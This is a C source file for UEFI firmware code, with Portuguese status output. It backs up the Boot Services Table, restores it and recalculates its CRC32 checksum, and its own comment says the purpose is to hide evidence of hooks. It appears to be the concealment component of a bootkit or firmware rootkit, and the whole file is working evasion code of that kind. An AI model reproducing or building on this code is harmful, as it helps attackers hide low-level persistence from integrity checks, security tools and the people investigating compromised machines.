#include "bstable.h"
#include "display.h"
#include <efi.h>
#include <efilib.h>

/**
 * Boot Services Table Integrity Implementation
 * 
 * Backs up and restores Boot Services Table to hide hook evidence.
 */

/* ══════════════════════════════════════════════════════════════
 * Boot Services Table Backup
 * ══════════════════════════════════════════════════════════════ */

static EFI_BOOT_SERVICES *BackupBootServices = NULL;
static BOOLEAN BackupCreated = FALSE;

/* ══════════════════════════════════════════════════════════════
 * Public API Implementation
 * ══════════════════════════════════════════════════════════════ */

/**
 * backup_boot_services_table - Create backup of Boot Services Table
 */
void backup_boot_services_table(EFI_SYSTEM_TABLE *SystemTable) {
    if (BackupCreated || !SystemTable || !SystemTable->BootServices) {
        return;
    }
    
    print_section(L"BOOT SERVICES BACKUP");
    
    EFI_BOOT_SERVICES *bs = SystemTable->BootServices;
    UINTN TableSize = bs->Hdr.HeaderSize;
    
    /* Allocate memory for backup */
    EFI_STATUS Status = uefi_call_wrapper(bs->AllocatePool, 3,
                                          EfiBootServicesData,
                                          TableSize,
                                          (VOID **)&BackupBootServices);
    
    if (EFI_ERROR(Status) || !BackupBootServices) {
        print_fail(L"Falha ao alocar memoria para backup");
        return;
    }
    
    /* Copy entire Boot Services Table */
    uefi_call_wrapper(bs->CopyMem, 3,
                      BackupBootServices,
                      bs,
                      TableSize);
    
    BackupCreated = TRUE;
    
    Print(L"  │  Status       : BACKUP CRIADO\n");
    Print(L"  │  Tamanho      : %d bytes\n", TableSize);
    Print(L"  │  CRC32        : 0x%08x\n", bs->Hdr.CRC32);
    Print(L"  │  Protecao     : Boot Services Table restauravel\n");
}

/**
 * restore_boot_services_table - Restore original Boot Services Table
 */
void restore_boot_services_table(EFI_SYSTEM_TABLE *SystemTable) {
    if (!BackupCreated || !BackupBootServices || !SystemTable) {
        return;
    }
    
    EFI_BOOT_SERVICES *bs = SystemTable->BootServices;
    UINTN TableSize = BackupBootServices->Hdr.HeaderSize;
    
    /* Restore entire Boot Services Table */
    uefi_call_wrapper(bs->CopyMem, 3,
                      bs,
                      BackupBootServices,
                      TableSize);
    
    /* Table is now pristine - CRC32 already correct from backup */
    
    /* Free backup memory */
    uefi_call_wrapper(bs->FreePool, 1, BackupBootServices);
    BackupBootServices = NULL;
    BackupCreated = FALSE;
}

/**
 * recalculate_bs_crc32 - Update Boot Services CRC32 checksum
 */
void recalculate_bs_crc32(EFI_SYSTEM_TABLE *SystemTable) {
    if (!SystemTable || !SystemTable->BootServices) {
        return;
    }
    
    EFI_BOOT_SERVICES *bs = SystemTable->BootServices;
    
    /* Zero out CRC32 field before calculation (per UEFI spec) */
    bs->Hdr.CRC32 = 0;
    
    /* Calculate new CRC32 */
    uefi_call_wrapper(bs->CalculateCrc32, 3,
                      bs,
                      bs->Hdr.HeaderSize,
                      &bs->Hdr.CRC32);
}